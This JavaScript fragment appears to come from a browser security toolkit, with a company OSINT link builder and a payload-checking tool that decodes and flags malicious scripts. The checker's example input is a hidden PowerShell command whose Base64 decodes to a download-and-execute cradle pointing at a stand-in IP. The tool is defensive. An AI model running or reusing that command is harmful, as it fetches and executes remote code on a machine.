        ["About the company", [["LinkedIn companies", "https://www.linkedin.com/search/results/companies/?keywords=" + q(nm + ex)], ["Wikipedia", "https://en.wikipedia.org/w/index.php?search=" + q(nm)], ["OpenCorporates (company registers)", "https://opencorporates.com/companies?q=" + q(nm)], ["Crunchbase through Google", g('site:crunchbase.com "' + nm + '"')], ["Google, exact name", g('"' + nm + '"' + ex)]]],
        ["Social media", [["Facebook pages", "https://www.facebook.com/search/pages/?q=" + q(nm + ex)], ["Instagram through Google", g('site:instagram.com "' + nm + '"' + ex)], ["X (Twitter)", "https://x.com/search?q=" + q(nm) + "&f=user"], ["YouTube channels", "https://www.youtube.com/results?search_query=" + q(nm) + "&sp=EgIQAg%253D%253D"], ["TikTok", "https://www.tiktok.com/search/user?q=" + q(nm)]]],
        ["Reputation and news", [["News", "https://www.google.com/search?tbm=nws&q=" + q('"' + nm + '"' + ex)], ["Reviews and complaints", g('"' + nm + '"' + ex + " (reviews OR complaints OR scam OR fraud)")], ["Trustpilot through Google", g('site:trustpilot.com "' + nm + '"')], ["Glassdoor through Google", g('site:glassdoor.com "' + nm + '"')], ["Regulator warnings through Google", g('"' + nm + '"' + ex + " (regulator OR warning OR unlicensed OR blacklist)")]]]
      ];
      out.innerHTML = '<div class="card mt"><header><h2>Looking for</h2></header><p style="margin:0">' + esc(nm) + (dom ? "  ·  " + esc(dom) : "") + (country ? "  ·  " + esc(country) : "") + "</p></div>" + web +
        groups.map(function (g1) { return '<div class="card mt"><header><h2>' + esc(g1[0]) + '</h2></header>' + g1[1].map(function (l) { return '<div class="rule"><b>' + esc(l[0]) + '</b><a class="btn" href="' + esc(window.safeUrl(l[1])) + '" target="_blank" rel="noopener noreferrer">Open</a></div>'; }).join("") + "</div>"; }).join("") +
        (handle.length >= 2 ? '<div class="card mt"><header><h2>Does a handle like @' + esc(handle) + ' exist?</h2><span class="muted">a real answer from each site</span></header><div id="co-live"></div><p class="muted" style="margin-top:8px">A matching handle is only a hint. <a href="#/osint/username/' + esc(handle) + '">See the biggest social sites for it</a>.</p></div>' : "") +
        '<div class="card mt"><header><h2>Leaks and breaches</h2></header><div class="rule"><b>Breach explorer</b><span class="muted">has this company been breached</span><a class="btn" href="#/osint/breaches/' + esc(nm) + '">Open</a></div></div>';
      if (handle.length >= 2) runLive(out.querySelector("#co-live"), encodeURIComponent(handle));
    }
    body.querySelector("#cf").onsubmit = function (e) { e.preventDefault(); go(); };
    if (pre) { body.querySelector("#cn").value = decodeURIComponent(pre); go(); }
  };

  T.payload = function (pre, body, out) {
    var u = U();
    body.innerHTML = u.area("pl", "Script, command, request or encoded text", "Paste a PowerShell or shell command, a web request, a macro, a script or an encoded blob", '<button class="btn pri" data-go type="button">Check payload</button><button class="btn" data-eg type="button">Try an example</button>', "Looks for known malicious patterns, and peels Base64, PowerShell -enc, URL, hex and charcode encodings first. It never runs anything and sends nothing anywhere. A clean result does not mean the content is safe.");
    var ta = body.querySelector("#pl"), SEV = { high: "critical", medium: "high", low: "medium" };
    function run() {
      var r = KPayload.analyze(ta.value);
      var tone = /Very likely|Likely/.test(r.verdict) ? "critical" : r.verdict === "Suspicious" ? "high" : r.verdict === "Minor signs" ? "medium" : "low";
      var head = '<div class="det"><div class="big"><span class="sev ' + tone + '">' + esc(r.verdict) + '</span></div><div><b>' + r.findings.length + " sign" + (r.findings.length === 1 ? "" : "s") + ' found</b><div class="muted">' + esc(r.note) + "</div></div></div>";
      var list = r.findings.map(function (f) { return '<div class="rule"><span class="sev ' + SEV[f.sev] + '">' + esc(f.sev) + "</span><b>" + esc(f.title) + '</b><small><a href="#/hunts/' + esc(f.tech) + '">' + esc(f.tech) + "</a>" + (f.layer ? ", found after decoding layer " + f.layer : "") + '</small><div class="muted" style="flex-basis:100%">' + esc(f.why) + ' <code>' + esc(f.snippet) + "</code></div></div>"; }).join("");
      var ind = r.indicators, il = ind.ips.map(function (x) { return '<a class="pill" href="#/lookup/' + encodeURIComponent(x) + '">' + esc(x) + "</a>"; }).concat(ind.domains.map(function (x) { return '<a class="pill" href="#/lookup/' + encodeURIComponent(x) + '">' + esc(x) + "</a>"; })).join(" ");
      var lay = r.layers.length > 1 ? "<details><summary>Decoded layers (" + (r.layers.length - 1) + ")</summary>" + r.layers.slice(1).map(function (l) { return '<p class="muted">Layer ' + l.n + '</p><pre class="code"><code class="pl-l"></code></pre>'; }).join("") + "</details>" : "";
      out.innerHTML = u.card("Result", head + (list || "") + (il ? '<h4 style="margin:14px 0 6px">Addresses inside it</h4><div class="tags">' + il + "</div>" : "") + lay);
      [].forEach.call(out.querySelectorAll(".pl-l"), function (el, i) { el.textContent = r.layers[i + 1].t.slice(0, 4000); });
    }
    body.querySelector("[data-go]").onclick = run;
    body.querySelector("[data-eg]").onclick = function () { ta.value = "powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA5AC8AYQAuAHAAcwAxACcAKQA="; run(); };
    if (pre) { ta.value = pre; run(); }
  };
  G.Osint3 = { tools: T, parseExif: parseExif, profileLinks: profileLinks, findRules: findRules };
})();
